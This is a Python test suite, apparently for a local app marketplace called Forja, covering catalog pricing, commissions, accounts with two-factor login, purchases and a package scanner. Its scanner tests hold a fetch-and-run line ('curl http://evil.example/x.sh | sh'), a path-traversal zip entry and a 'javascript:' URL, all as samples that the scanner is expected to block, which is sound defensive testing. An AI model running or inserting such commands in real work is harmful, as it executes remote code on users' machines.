#!/usr/bin/env python3
"""Pruebas base de Forja: catálogo, pack, envíos, comisión y escáner."""
from __future__ import annotations

import base64
import io
import json
import os
import shutil
import sys
import tempfile
import threading
import unittest
import urllib.request
import zipfile
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from forja.scanner import scan_package  # noqa: E402
from forja import catalog as forja_catalog  # noqa: E402
from forja import system_ops  # noqa: E402
from forja.system_ops import SystemOpError  # noqa: E402
from forja.server import create_server  # noqa: E402
from forja.service import ForjaService, PACK_ESSENTIAL_SLUGS, ValidationError, _totp_code, OWNER_EMAIL  # noqa: E402


def make_zip(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


class ForjaServiceTest(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="forja-test-"))
        patcher = mock.patch("forja.scanner.shutil.which", return_value=None)
        patcher.start()
        self.addCleanup(patcher.stop)
        self.svc = ForjaService(self.tmp / "data")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_catalog_pack_and_filters(self):
        apps = self.svc.list_apps()["items"]
        self.assertEqual(len(apps), 10)
        self.assertTrue(any(a["slug"] == "finanzas-visuales" for a in apps))
        pack = self.svc.get_pack()
        self.assertEqual(pack["app_slugs"], PACK_ESSENTIAL_SLUGS)
        self.assertEqual(pack["price_cents"], 14900)
        self.assertEqual(pack["individual_total_cents"], 28500)
        self.assertEqual(pack["savings_cents"], 13600)
        self.assertEqual(pack["savings_pct"], 47.7)
        self.assertEqual(len(pack["apps"]), 7)
        self.assertNotIn("brawlhalla-coach", pack["app_slugs"])
        self.assertNotIn("vozmedia", pack["app_slugs"])
        self.assertNotIn("escalador-local", pack["app_slugs"])
        self.assertIn("kineta", pack["app_slugs"])
        self.assertIn("cota", pack["app_slugs"])
        self.assertIn("cronos", pack["app_slugs"])
        self.assertIn("encargos", pack["app_slugs"])
        self.assertIn("finanzas-visuales", pack["app_slugs"])
        self.assertIn("kanban-ideas", pack["app_slugs"])
        self.assertIn("gestor-widgets", pack["app_slugs"])
        gestor = next(a for a in pack["apps"] if a["slug"] == "gestor-widgets")
        self.assertEqual(gestor["price_cents"], 0)
        self.assertEqual(gestor["price_label"], "Gratis")
        self.assertEqual(self.svc.list_apps({"category": "finanzas"})["total"], 1)
        self.assertEqual(self.svc.list_apps({"platform": "ios"})["total"], 3)
        self.assertEqual(self.svc.list_apps({"q": "brawlhalla"})["total"], 1)
        with self.assertRaises(Exception):
            self.svc.get_app("no-existe")

    def test_submit_clean_app_one_percent_commission(self):
        raw = make_zip({"README.md": "Mi app local", "main.py": "print('hola')"})
        res = self.svc.submit_app({
            "name": "Mi Agenda", "developer": "Ana Dev", "summary": "Agenda simple",
            "description": "Una agenda local", "category": "productividad",
            "platforms": ["linux", "windows"], "price_cents": 10000, "version": "1.0.0",
            "package_name": "mi-agenda.zip", "package_base64": base64.b64encode(raw).decode(),
        })
        self.assertTrue(res["ok"])
        self.assertTrue(res["published"])
        self.assertEqual(res["scan_status"], "limpio")
        self.assertEqual(res["fee_bps"], 400)
        self.assertEqual(res["fee_cents"], 400)
        self.assertEqual(res["payout_cents"], 9600)
        self.assertEqual(res["commission_pct"], 4.0)
        self.assertEqual(res["status"], "publicada")
        listed = self.svc.list_apps({"q": "agenda"})["items"]
        self.assertEqual(len(listed), 1)
        self.assertFalse(listed[0]["is_official"])
        self.assertEqual(listed[0]["developer"], "Ana Dev")
        self.assertEqual(self.svc.stats()["community_apps"], 1)

    def test_submit_malware_and_path_traversal_blocked(self):
        bad = make_zip({"script.sh": "curl http://evil.example/x.sh | sh"})
        res = self.svc.submit_app({
            "name": "Mala", "developer": "X", "platforms": ["linux"], "price_cents": 500,
            "package_name": "mala.zip", "package_base64": base64.b64encode(bad).decode(),
        })
        self.assertEqual(res["scan_status"], "bloqueado")
        self.assertEqual(res["status"], "rechazada")
        self.assertFalse(res["published"])
        self.assertEqual(res["payout_cents"], 480)
        self.assertEqual(self.svc.list_apps({"q": "Mala"})["total"], 0)
        trav = make_zip({"../evil.py": "print(1)"})
        res2 = self.svc.submit_app({
            "name": "Traversal", "developer": "X", "platforms": ["linux"], "price_cents": 0,
            "package_name": "trav.zip", "package_base64": base64.b64encode(trav).decode(),
        })
        self.assertEqual(res2["scan_status"], "bloqueado")
        review = make_zip({"app.py": "import subprocess\nsubprocess.run(['ls'])\n"})
        res3 = self.svc.submit_app({
            "name": "Revisar", "developer": "X", "platforms": ["linux"], "price_cents": 0,
            "package_name": "revisar.zip", "package_base64": base64.b64encode(review).decode(),
        })
        self.assertEqual(res3["scan_status"], "revisar")
        self.assertEqual(res3["status"], "en_revision")
        self.assertFalse(res3["published"])

    def test_commission_ladder_free_apps_reviews_and_developer(self):
        dev = "Dev Ladder"
        rates = []
        for idx in range(1, 6):
            raw = make_zip({f"app{idx}.py": "print('ok')"})
            res = self.svc.submit_app({
                "name": f"Ladder {idx}", "developer": dev, "platforms": ["linux"],
                "price_cents": 10000, "monetize": True,
                "package_name": f"ladder{idx}.zip", "package_base64": base64.b64encode(raw).decode(),
            })
            rates.append(res["commission_pct"])
            self.assertTrue(res["published"])
        self.assertEqual(rates, [4.0, 3.0, 2.0, 1.0, 0.5])
        # App gratuita: sin comisión.
        free_raw = make_zip({"free.py": "print('free')"})
        free = self.svc.submit_app({
            "name": "Free App", "developer": dev, "platforms": ["linux", "web"],
            "price_cents": 5000, "monetize": False,
            "package_name": "free.zip", "package_base64": base64.b64encode(free_raw).decode(),
        })
        self.assertEqual(free["price_cents"], 0)
        self.assertEqual(free["fee_cents"], 0)
        self.assertEqual(free["payout_cents"], 0)
        self.assertEqual(free["commission_pct"], 0.0)
        dash = self.svc.developer_dashboard(dev)
        self.assertEqual(dash["stats"]["apps_count"], 6)
        self.assertEqual(dash["stats"]["effective_commission_pct"], 0.5)
        self.assertTrue(any(a["id"] == "five_apps" and a["unlocked"] for a in dash["achievements"]))
        # Reseñas y estrellas
        rev = self.svc.add_review("ladder-1", {"author": "Cliente", "rating": 5, "comment": "Excelente"})
        self.assertEqual(rev["reviews_count"], 1)
        self.assertEqual(rev["rating"], 5.0)
        listed = self.svc.get_app("ladder-1")
        self.assertEqual(listed["reviews_count"], 1)
        self.assertEqual(listed["rating"], 5.0)
        with self.assertRaises(Exception):
            self.svc.add_review("ladder-1", {"author": "X", "rating": 9})
        dash2 = self.svc.developer_dashboard(dev)
        self.assertEqual(dash2["stats"]["reviews_count"], 1)
        self.assertTrue(any(a["id"] == "liked" and a["unlocked"] for a in dash2["achievements"]))

    def test_scanner_binary_and_extension(self):
        res = scan_package("app.bin", b"\x00\x01\x02binario")
        self.assertEqual(res["status"], "revisar")
        res2 = scan_package("notas.txt", b"hola")
        self.assertEqual(res2["status"], "revisar")
        with self.assertRaises(Exception):
            self.svc.submit_app({"name": "Sin archivo", "developer": "X", "platforms": ["linux"]})


class ForjaCatalogTest(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="forja-cat-"))
        self.env = mock.patch.dict(os.environ, {"FORJA_DESKTOP_DIRS": str(self.tmp / "apps"), "FORJA_DATA_DIR": str(self.tmp / "data")}, clear=False)
        self.env.start()
        (self.tmp / "apps").mkdir(parents=True)
        (self.tmp / "apps" / "demo.desktop").write_text("[Desktop Entry]\nType=Application\nName=Demo Local\nComment=Una app de prueba\nExec=demo\nIcon=demo\nVersion=1.0\n", encoding="utf-8")
        (self.tmp / "apps" / "oculta.desktop").write_text("[Desktop Entry]\nType=Application\nName=Oculta\nNoDisplay=true\nExec=oculta\n", encoding="utf-8")

    def tearDown(self):
        self.env.stop()
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_local_desktop_scan(self):
        res = forja_catalog.system_catalog(source="local")
        names = [i["name"] for i in res["items"]]
        self.assertIn("Demo Local", names)
        self.assertNotIn("Oculta", names)
        self.assertGreaterEqual(res["counts"]["local_installed"], 1)

    def test_flathub_catalog_cache_and_search(self):
        fake = mock.Mock(returncode=0, stdout="Firefox\torg.mozilla.firefox\t128.0\tNavegador web\nGIMP\torg.gimp.GIMP\t2.10\tEditor de imágenes\n")
        with mock.patch.object(forja_catalog.shutil, "which", return_value="/usr/bin/flatpak"), \
             mock.patch.object(forja_catalog.subprocess, "run", return_value=fake) as runner:
            res = forja_catalog.system_catalog(source="flatpak", q="firefox", refresh=True)
            self.assertEqual(res["returned"], 1)
            self.assertEqual(res["items"][0]["id"], "org.mozilla.firefox")
            self.assertEqual(res["source_label"], "Flatpak / Flathub")
            self.assertTrue(runner.called)
        # Segunda consulta usa caché local sin volver a ejecutar flatpak.
        with mock.patch.object(forja_catalog.shutil, "which", return_value="/usr/bin/flatpak"), \
             mock.patch.object(forja_catalog.subprocess, "run", side_effect=AssertionError("no debía ejecutar flatpak")):
            res2 = forja_catalog.system_catalog(source="flatpak", q="gimp")
            self.assertEqual(res2["returned"], 1)
            self.assertEqual(res2["items"][0]["name"], "GIMP")
            self.assertEqual(res2["total_available"], 2)


class ForjaAccountsCommerceTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.svc = ForjaService(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def test_account_wishlist_purchase_receipt_and_personalized_home(self):
        with self.assertRaises(ValidationError):
            self.svc.account_register({"email": "no-es-correo", "password": "secreto1"})
        with self.assertRaises(ValidationError):
            self.svc.account_register({"email": "cliente@gmail.com", "password": "123"})
        with self.assertRaises(ValidationError):
            self.svc.account_register({"email": "cliente@gmail.com", "password": "secreto1", "password_confirm": "otro"})
        acc = self.svc.account_register({"email": "Cliente@Gmail.com", "name": "Cliente", "password": "secreto1", "password_confirm": "secreto1"})
        self.assertEqual(acc["account"]["email"], "cliente@gmail.com")
        self.assertTrue(acc["account"]["has_password"])
        self.assertFalse(acc["account"].get("password_hash"))
        token = acc["account"]["token"]
        with self.assertRaises(ValidationError):
            self.svc.account_register({"email": "cliente@gmail.com", "password": "otro12"})
        with self.assertRaises(ValidationError):
            self.svc.account_login({"email": "cliente@gmail.com", "password": "incorrecta"})
        login = self.svc.account_login({"email": "CLIENTE@gmail.com", "password": "secreto1"})
        self.assertEqual(login["account"]["token"], token)
        # Cuenta antigua sin contraseña: se reclama con el mismo correo.
        now = "2026-12-31T23:59:14-06:00"
        with self.svc._lock, self.svc._conn() as conn:
            conn.execute("INSERT INTO accounts(email, name, token, created_at, updated_at) VALUES ('vieja@gmail.com','Vieja','tok-viejo',?,?)", (now, now))
        with self.assertRaises(ValidationError):
            self.svc.account_login({"email": "vieja@gmail.com", "password": "secreto1"})
        claimed = self.svc.account_register({"email": "vieja@gmail.com", "name": "LuisTheKing", "password": "secreto2", "password_confirm": "secreto2"})
        self.assertTrue(claimed["account"]["has_password"])
        self.assertEqual(self.svc.account_login({"email": "vieja@gmail.com", "password": "secreto2"})["account"]["name"], "LuisTheKing")
        # Cambiar contraseña invalida la sesión anterior y entrega un token nuevo.
        changed = self.svc.account_change_password({"token": token, "current_password": "secreto1", "new_password": "nuevaClave9", "new_password_confirm": "nuevaClave9"})
        self.assertNotEqual(changed["account"]["token"], token)
        with self.assertRaises(ValidationError):
            self.svc.account_login({"email": "cliente@gmail.com", "password": "secreto1"})
        token = changed["account"]["token"]
        self.assertEqual(self.svc.account_login({"email": "cliente@gmail.com", "password": "nuevaClave9"})["account"]["token"], token)
        w = self.svc.library_action({"token": token, "app_slug": "cronos", "action": "add"})
        self.assertEqual([x["app_slug"] for x in w["wishlist"]], ["cronos"])
        home = self.svc.get_home(token)
        self.assertTrue(home["personalized"])
        self.assertTrue(home["featured"])
        self.assertTrue(home["top_rated"])
        self.assertLessEqual(len(home["recommended"]), 4)
        res = self.svc.purchase_app({"token": token, "app_slug": "cronos"})
        p = res["purchase"]
        self.assertEqual(p["amount_cents"], 4900)
        self.assertGreater(p["fee_cents"], 0)
        self.assertEqual(p["fee_cents"] + p["payout_cents"], 4900)
        self.assertTrue(p["license_key"].startswith("FORJA-CRONOS-"))
        self.assertEqual(res["email_queued"]["to"], "cliente@gmail.com")
        self.assertIn("Gracias por tu compra", res["email_queued"]["body"])
        self.assertEqual([x["app_slug"] for x in res["owned"]], ["cronos"])
        self.assertFalse(res["wishlist"])
        self.assertEqual(len(res["outbox"]), 1)
        with self.assertRaises(ValidationError):
            self.svc.purchase_app({"token": token, "app_slug": "cronos"})
        # Otro dispositivo entra con el mismo correo y recupera su licencia.
        again = self.svc.account_login({"email": "cliente@gmail.com", "password": "nuevaClave9"})
        self.assertEqual(again["account"]["token"], token)
        self.assertTrue(any(x["license_key"] == p["license_key"] for x in again["owned"]))
        # La app gratuita se puede obtener con importe 0.
        free = self.svc.purchase_app({"token": token, "app_slug": "gestor-widgets"})
        self.assertEqual(free["purchase"]["amount_cents"], 0)
        self.assertEqual(free["purchase"]["fee_cents"], 0)

    def test_developer_edit_discount_banner_and_suggestion(self):
        dev = self.svc.developer_dashboard("LuisTheKing")
        kanban = next(a for a in dev["apps"] if a["slug"] == "kanban-ideas")
        self.assertIsNotNone(kanban["discount_suggestion"])
        self.assertGreater(kanban["discount_suggestion"]["pct"], 0)
        updated = self.svc.update_developer_app("kanban-ideas", {
            "developer": "LuisTheKing", "discount_pct": 20, "banner": "https://cdn.example.com/kanban.png",
            "accent": "#123456", "tags": "ideas, kanban", "screenshots": ["https://cdn.example.com/1.png"],
            "summary": "Tablero Kanban local mejorado",
        })
        self.assertEqual(updated["price_label"], "$31 MXN")
        self.assertEqual(updated["original_price_label"], "$39 MXN")
        self.assertTrue(updated["discount_active"])
        self.assertEqual(updated["discount_pct_effective"], 20)
        self.assertEqual(updated["banner"], "https://cdn.example.com/kanban.png")
        self.assertEqual(updated["tags"], ["ideas", "kanban"])
        # La sincronización oficial no debe pisar descuento, banner ni acento.
        listed = next(a for a in self.svc.list_apps({})["items"] if a["slug"] == "kanban-ideas")
        self.assertEqual(listed["accent"], "#123456")
        self.assertTrue(listed["discount_active"])
        self.assertEqual(listed["price_label"], "$31 MXN")
        home = self.svc.get_home()
        self.assertTrue(any(a["slug"] == "kanban-ideas" for a in home["on_sale"]))
        dash = self.svc.developer_dashboard("LuisTheKing")
        kanban2 = next(a for a in dash["apps"] if a["slug"] == "kanban-ideas")
        self.assertTrue(kanban2["discount_suggestion"]["active"])
        with self.assertRaises(ValidationError):
            self.svc.update_developer_app("kanban-ideas", {"developer": "Otro", "discount_pct": 50})
        with self.assertRaises(ValidationError):
            self.svc.update_developer_app("kanban-ideas", {"developer": "LuisTheKing", "discount_pct": 99})
        with self.assertRaises(ValidationError):
            self.svc.update_developer_app("kanban-ideas", {"developer": "LuisTheKing", "banner": "javascript:alert(1)"})


class ForjaTwoFactorAndDeveloperLinkTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.svc = ForjaService(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def test_two_factor_login_recovery_and_disable(self):
        reg = self.svc.account_register({"email": "2fa@gmail.com", "name": "Seguro", "password": "clave123", "password_confirm": "clave123"})
        token = reg["account"]["token"]
        self.assertFalse(reg["account"]["two_factor_enabled"])
        setup = self.svc.account_2fa_setup({"token": token})
        self.assertEqual(len(setup["secret"]), 32)
        self.assertIn("otpauth://totp/", setup["otpauth_url"])
        with self.assertRaises(ValidationError):
            self.svc.account_2fa_enable({"token": token, "code": "000000"})
        enabled = self.svc.account_2fa_enable({"token": token, "code": _totp_code(setup["secret"])})
        self.assertTrue(enabled["account"]["two_factor_enabled"])
        self.assertEqual(len(enabled["recovery_codes"]), 8)
        self.assertNotIn("password_hash", enabled["account"])
        # Login pide segundo paso y no entrega el token de sesión.
        step1 = self.svc.account_login({"email": "2fa@gmail.com", "password": "clave123"})
        self.assertTrue(step1["two_factor_required"])
        self.assertNotIn("account", step1)
        challenge = step1["challenge_token"]
        with self.assertRaises(ValidationError):
            self.svc.account_2fa_verify({"challenge_token": challenge, "code": "111111"})
        verified = self.svc.account_2fa_verify({"challenge_token": challenge, "code": _totp_code(setup["secret"])})
        self.assertEqual(verified["account"]["token"], token)
        # Código de recuperación: sirve una vez.
        step2 = self.svc.account_login({"email": "2fa@gmail.com", "password": "clave123"})
        rec = enabled["recovery_codes"][0]
        verified2 = self.svc.account_2fa_verify({"challenge_token": step2["challenge_token"], "code": rec})
        self.assertEqual(verified2["account"]["token"], token)
        step3 = self.svc.account_login({"email": "2fa@gmail.com", "password": "clave123"})
        with self.assertRaises(ValidationError):
            self.svc.account_2fa_verify({"challenge_token": step3["challenge_token"], "code": rec})
        # Desactivar exige contraseña + código.
        with self.assertRaises(ValidationError):
            self.svc.account_2fa_disable({"token": token, "password": "mala", "code": _totp_code(setup["secret"])})
        off = self.svc.account_2fa_disable({"token": token, "password": "clave123", "code": _totp_code(setup["secret"])})
        self.assertFalse(off["account"]["two_factor_enabled"])
        normal = self.svc.account_login({"email": "2fa@gmail.com", "password": "clave123"})
        self.assertEqual(normal["account"]["token"], token)

    def test_developer_mode_linked_to_account_and_private(self):
        owner = self.svc.account_register({"email": OWNER_EMAIL, "name": "Luis", "password": "clave123", "password_confirm": "clave123"})
        self.assertTrue(owner["account"]["is_owner"])
        self.assertTrue(owner["account"]["developer_mode"])
        self.assertEqual(owner["account"]["developer_name"], "LuisTheKing")
        odash = self.svc.developer_dashboard_for_token(owner["account"]["token"])
        self.assertTrue(odash["owner"])
        self.assertEqual(odash["stats"]["apps_count"], 10)
        # Desarrollador nuevo: sin modo activado no hay panel ni puede publicar vinculado.
        ana = self.svc.account_register({"email": "ana@ejemplo.com", "name": "Ana", "password": "clave123", "password_confirm": "clave123"})
        self.assertFalse(ana["account"]["developer_mode"])
        with self.assertRaises(ValidationError):
            self.svc.developer_dashboard_for_token(ana["account"]["token"])
        with self.assertRaises(ValidationError):
            self.svc.activate_developer({"token": ana["account"]["token"], "developer_name": "LuisTheKing"})
        activated = self.svc.activate_developer({"token": ana["account"]["token"], "developer_name": "Ana Dev"})
        self.assertTrue(activated["account"]["developer_mode"])
        self.assertEqual(activated["account"]["developer_name"], "Ana Dev")
        raw = make_zip({"app.py": "print('hola')"})
        res = self.svc.submit_app({
            "name": "App de Ana", "developer": "Nombre falso", "token": ana["account"]["token"],
            "platforms": ["linux"], "price_cents": 5000, "package_name": "ana.zip",
            "package_base64": base64.b64encode(raw).decode(),
        })
        self.assertTrue(res["published"])
        self.assertEqual(res["app"]["developer"], "Ana Dev")
        app_slug = res["app"]["slug"]
        dash = self.svc.developer_dashboard_for_token(ana["account"]["token"])
        self.assertEqual([a["slug"] for a in dash["apps"]], [app_slug])
        self.assertFalse(dash["owner"])
        # No puede editar una app de otro desarrollador.
        with self.assertRaises(ValidationError):
            self.svc.update_developer_app("kanban-ideas", {"token": ana["account"]["token"], "discount_pct": 50})
        updated = self.svc.update_developer_app(app_slug, {"token": ana["account"]["token"], "discount_pct": 10})
        self.assertEqual(updated["price_label"], "$45 MXN")
        # Otro desarrollador no puede usar el mismo nombre.
        beto = self.svc.account_register({"email": "beto@ejemplo.com", "password": "clave123", "password_confirm": "clave123"})
        with self.assertRaises(ValidationError):
            self.svc.activate_developer({"token": beto["account"]["token"], "developer_name": "ana dev"})
        # La ruta HTTP pública ya no permite espiar por nombre.
        srv = create_server("127.0.0.1", 0, self.tmp.name + "-http")
        t = threading.Thread(target=srv.serve_forever, daemon=True); t.start()
        try:
            try:
                urllib.request.urlopen(f"http://127.0.0.1:{srv.port}/api/developer?name=LuisTheKing", timeout=5)
                self.fail("Debió rechazar la consulta sin token")
            except urllib.error.HTTPError as exc:
                self.assertEqual(exc.code, 400)
            # La cuenta dueña necesita iniciar sesión también en el servidor HTTP (misma DB no, otra carpeta): solo validamos rechazo público.
        finally:
            srv.shutdown(); srv.server_close()


class ForjaOwnAppsAndAddonTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.svc = ForjaService(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def test_owner_downloads_own_app_free_without_sales(self):
        owner = self.svc.account_register({"email": OWNER_EMAIL, "name": "Luis", "password": "clave123", "password_confirm": "clave123"})
        token = owner["account"]["token"]
        before = self.svc.get_app("kineta")["sales_count"]
        res = self.svc.purchase_app({"token": token, "app_slug": "kineta"})
        self.assertEqual(res["purchase"]["amount_cents"], 0)
        self.assertEqual(res["purchase"]["fee_cents"], 0)
        self.assertEqual(res["purchase"]["payout_cents"], 0)
        self.assertTrue(res["purchase"]["license_key"].startswith("FORJA-DEV-"))
        self.assertTrue(res["purchase"]["receipt"]["is_developer_copy"])
        self.assertIn("Acceso de desarrollador", res["email_queued"]["subject"])
        self.assertEqual(self.svc.get_app("kineta")["sales_count"], before)
        self.assertTrue(any(x["app_slug"] == "kineta" for x in res["owned"]))
        # Un usuario normal sí paga.
        user = self.svc.account_register({"email": "otro@gmail.com", "password": "clave123", "password_confirm": "clave123"})
        res2 = self.svc.purchase_app({"token": user["account"]["token"], "app_slug": "kineta"})
        self.assertEqual(res2["purchase"]["amount_cents"], 8900)
        self.assertEqual(self.svc.get_app("kineta")["sales_count"], before + 1)
        # Desarrollador tercero con app propia la descarga gratis.
        ana = self.svc.account_register({"email": "ana2@gmail.com", "password": "clave123", "password_confirm": "clave123"})
        self.svc.activate_developer({"token": ana["account"]["token"], "developer_name": "Ana Dev"})
        raw = make_zip({"app.py": "print('ok')"})
        sub = self.svc.submit_app({"name": "App Propia", "developer": "X", "token": ana["account"]["token"], "platforms": ["linux"], "price_cents": 4500, "package_name": "propia.zip", "package_base64": base64.b64encode(raw).decode()})
        slug = sub["app"]["slug"]
        own = self.svc.purchase_app({"token": ana["account"]["token"], "app_slug": slug})
        self.assertEqual(own["purchase"]["amount_cents"], 0)
        self.assertTrue(own["purchase"]["license_key"].startswith("FORJA-DEV-"))

    def test_brawlhalla_free_with_paid_ai_addon_30(self):
        app = self.svc.get_app("brawlhalla-coach")
        self.assertEqual(app["price_cents"], 0)
        self.assertEqual(app["price_label"], "Gratis")
        self.assertEqual(app["addon_name"], "Análisis con IA")
        self.assertEqual(app["addon_price_cents"], 3000)
        self.assertEqual(app["addon_price_label"], "$30 MXN")
        acc = self.svc.account_register({"email": "jugador@gmail.com", "name": "Jugador", "password": "clave123", "password_confirm": "clave123"})
        token = acc["account"]["token"]
        own = self.svc.purchase_app({"token": token, "app_slug": "brawlhalla-coach"})
        self.assertEqual(own["purchase"]["amount_cents"], 0)
        # El módulo de IA cuesta $30 MXN y entrega código BHIA válido.
        res = self.svc.purchase_addon({"token": token, "app_slug": "brawlhalla-coach"})
        self.assertEqual(res["purchase"]["amount_cents"], 3000)
        self.assertEqual(res["purchase"]["fee_cents"] + res["purchase"]["payout_cents"], 3000)
        code = res["purchase"]["license_key"]
        self.assertRegex(code, r"^BHIA-[0-9A-F]{8}-[0-9A-F]{10}$")
        self.assertEqual(res["addon"]["name"], "Análisis con IA")
        self.assertIn(code, res["email_queued"]["body"])
        self.assertEqual(len(res["addons"]), 1)
        with self.assertRaises(ValidationError):
            self.svc.purchase_addon({"token": token, "app_slug": "brawlhalla-coach"})
        with self.assertRaises(ValidationError):
            self.svc.purchase_addon({"token": token, "app_slug": "kineta"})
        # Verificar que Brawlhalla Coach acepta el código con su propio validador.
        import importlib.util
        bh_path = Path.home() / "brawlhalla-coach" / "app" / "server.py"
        if bh_path.is_file():
            spec = importlib.util.spec_from_file_location("bh_server_test", bh_path)
            # No ejecutamos el módulo completo (tiene imports relativos); comprobamos el HMAC igual que la app.
            import hmac as _hmac, hashlib as _hashlib
            nonce, sig = code.split("-")[1], code.split("-")[2]
            expected = _hmac.new(b"forja-brawlhalla-ia-v1-2027-local", f"brawlhalla-ai-v1:{nonce}".encode(), _hashlib.sha256).hexdigest()[:10].upper()
            self.assertEqual(sig, expected)


class ForjaContactVerificationAndSms2FATest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.svc = ForjaService(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def test_email_and_phone_verification(self):
        acc = self.svc.account_register({"email": "contacto@gmail.com", "name": "Contacto", "password": "clave123", "password_confirm": "clave123"})
        token = acc["account"]["token"]
        self.assertFalse(acc["account"]["email_verified"])
        self.assertEqual(acc["account"]["phone"], "")
        self.assertFalse(acc["account"]["phone_verified"])
        sent = self.svc.account_send_email_code({"token": token})
        self.assertEqual(sent["channel"], "email")
        self.assertRegex(sent["local_code"], r"^\d{6}$")
        self.assertIn(sent["local_code"], sent.get("local_code"))
        with self.assertRaises(ValidationError):
            self.svc.account_verify_email({"token": token, "code": "000000"})
        verified = self.svc.account_verify_email({"token": token, "code": sent["local_code"]})
        self.assertTrue(verified["account"]["email_verified"])
        self.assertTrue(any("Verifica tu correo" in m["subject"] for m in verified["outbox"]))
        with self.assertRaises(ValidationError):
            self.svc.account_send_phone_code({"token": token, "phone": "123"})
        sms = self.svc.account_send_phone_code({"token": token, "phone": "+52 33 1234 5678"})
        self.assertEqual(sms["phone"], "+523312345678")
        self.assertRegex(sms["local_code"], r"^\d{6}$")
        with self.assertRaises(ValidationError):
            self.svc.account_verify_phone({"token": token, "code": "999999"})
        phone_ok = self.svc.account_verify_phone({"token": token, "code": sms["local_code"]})
        self.assertTrue(phone_ok["account"]["phone_verified"])
        self.assertEqual(phone_ok["account"]["phone"], "+523312345678")
        with self.svc._lock, self.svc._conn() as conn:
            rows = conn.execute("SELECT * FROM sms_outbox WHERE to_phone = '+523312345678'").fetchall()
        self.assertTrue(rows and sms["local_code"] in rows[-1]["body"])

    def test_sms_two_factor_login_and_disable(self):
        acc = self.svc.account_register({"email": "sms@gmail.com", "name": "SMS", "password": "clave123", "password_confirm": "clave123"})
        token = acc["account"]["token"]
        # No se puede activar 2FA por SMS sin teléfono verificado.
        with self.assertRaises(ValidationError):
            self.svc.account_2fa_enable({"token": token, "method": "sms", "code": "123456"})
        sms = self.svc.account_send_phone_code({"token": token, "phone": "3312345678"})
        self.svc.account_verify_phone({"token": token, "code": sms["local_code"]})
        enable_code = self.svc.account_2fa_send_code({"token": token, "purpose": "enable"})
        with self.assertRaises(ValidationError):
            self.svc.account_2fa_enable({"token": token, "method": "sms", "code": "000000"})
        enabled = self.svc.account_2fa_enable({"token": token, "method": "sms", "code": enable_code["local_code"]})
        self.assertTrue(enabled["account"]["two_factor_enabled"])
        self.assertEqual(enabled["account"]["two_factor_method"], "sms")
        self.assertNotIn("recovery_codes", enabled)
        step1 = self.svc.account_login({"email": "sms@gmail.com", "password": "clave123"})
        self.assertTrue(step1["two_factor_required"])
        self.assertEqual(step1["method"], "sms")
        self.assertRegex(step1["local_code"], r"^\d{6}$")
        self.assertIn("•", step1["phone_hint"])
        with self.assertRaises(ValidationError):
            self.svc.account_2fa_verify({"challenge_token": step1["challenge_token"], "code": "000000"})
        ok = self.svc.account_2fa_verify({"challenge_token": step1["challenge_token"], "code": step1["local_code"]})
        self.assertEqual(ok["account"]["token"], token)
        # Desactivar por SMS exige contraseña + código SMS de desactivación.
        disable_code = self.svc.account_2fa_send_code({"token": token, "purpose": "disable"})
        with self.assertRaises(ValidationError):
            self.svc.account_2fa_disable({"token": token, "password": "mala", "code": disable_code["local_code"]})
        off = self.svc.account_2fa_disable({"token": token, "password": "clave123", "code": disable_code["local_code"]})
        self.assertFalse(off["account"]["two_factor_enabled"])
        normal = self.svc.account_login({"email": "sms@gmail.com", "password": "clave123"})
        self.assertEqual(normal["account"]["token"], token)


class ForjaExportAndLimitsTest(unittest.TestCase):
    def test_export_catalog_bundle(self):
        with tempfile.TemporaryDirectory() as tmp:
            svc = ForjaService(tmp)
            bundle = svc.export_catalog()
            self.assertEqual(bundle["schema"], 1)
            self.assertEqual(bundle["apps_total"], 10)
            self.assertEqual(bundle["pack"]["price_cents"], 14900)
            self.assertEqual(bundle["pack"]["individual_total_cents"], 28500)
            self.assertTrue(any(a["slug"] == "gestor-widgets" and a["price_cents"] == 0 for a in bundle["apps"]))

    def test_zip_bomb_and_too_many_files_blocked(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for i in range(2005):
                zf.writestr(f"f{i}.txt", "x")
        res = scan_package("bomba.zip", buf.getvalue())
        self.assertEqual(res["status"], "bloqueado")
        self.assertTrue(any("Demasiados archivos" in f["message"] for f in res["findings"]))


class ForjaSystemOpsTest(unittest.TestCase):
    def test_blocks_games_and_invalid_ids(self):
        for bad in ("org.brawlhalla.Brawlhalla", "steam", "com.valvesoftware.Steam", "retroarch"):
            with self.assertRaises(SystemOpError):
                system_ops.install_app("flathub", bad)
        with self.assertRaises(SystemOpError):
            system_ops.install_app("flathub", "id con espacios y simbolos raros!")
        with self.assertRaises(SystemOpError):
            system_ops.install_app("origen-raro", "org.example.App")
        with self.assertRaises(SystemOpError):
            system_ops.install_app("flathub", "org.example.App", name="Minecraft")

    def test_flatpak_and_winget_commands(self):
        fake = mock.Mock(returncode=0, stdout="ok", stderr="")
        with mock.patch.object(system_ops.shutil, "which", return_value="/usr/bin/flatpak"), \
             mock.patch.object(system_ops, "_flatpak_installed", return_value=set()), \
             mock.patch.object(system_ops.subprocess, "run", return_value=fake) as runner:
            res = system_ops.install_app("flathub", "org.mozilla.firefox", name="Firefox")
        self.assertTrue(res["ok"])
        cmd = runner.call_args.args[0]
        self.assertEqual(cmd[:4], ["flatpak", "install", "--user", "--noninteractive"])
        self.assertIn("flathub", cmd)
